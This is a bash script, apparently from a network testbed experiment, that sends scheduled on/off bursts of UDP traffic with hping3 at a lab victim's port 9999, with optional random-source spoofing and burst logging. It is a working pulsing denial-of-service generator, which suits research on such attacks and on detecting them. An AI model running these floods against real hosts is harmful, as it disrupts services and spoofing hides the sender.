#!/bin/bash
# Attacker N: waits for /captures/schedule.csv, then fires the episodes it takes part in (N <= attackers).
# Each pulse: UDP to the victim's port 9999 for ON s, every T s, rate-capped at 1 pkt / 100 µs
# (about 80 Mbit/s offered against the 10 Mbit/s bottleneck). Only the victim is ever targeted.
. /tb/common.sh
route_via 10.10.0.10/32 10.10.0.254   # to the victim only via the router
me=$1; sched=/captures/schedule.csv; log=/captures/bursts_attacker$me.csv
until_epoch() { local d; d=$(awk -v t="$1" -v n="$(date +%s.%N)" 'BEGIN {d = t - n; print (d > 0 ? d : 0)}'); sleep "$d"; }
while [ ! -s "$sched" ]; do sleep 1; done
sleep 1                                                    # let the writer finish the file
echo "episode,burst_start,burst_end" > "$log"
tail -n +2 "$sched" | while IFS=, read -r ep round T ON na spoof start end; do
    [ "$me" -le "$na" ] || continue
    [ "$start" -ge "$(date +%s)" ] || continue             # never replay a stale or past schedule
    src=""; [ "$spoof" = 1 ] && src="--rand-source"
    k=0
    while :; do
        b=$(awk -v s="$start" -v k="$k" -v T="$T" 'BEGIN {printf "%.3f", s + k * T}')
        awk -v b="$b" -v on="$ON" -v e="$end" 'BEGIN {exit !(b + on <= e)}' || break
        until_epoch "$b"
        t0=$(date +%s.%N)
        timeout "$ON" hping3 --udp -p 9999 -d 1000 -i u100 $src 10.10.0.10 >/dev/null 2>&1 || true
        echo "$ep,$t0,$(date +%s.%N)" >> "$log"
        k=$((k + 1))
    done
done
echo "attacker $me: schedule done"
exec sleep infinity
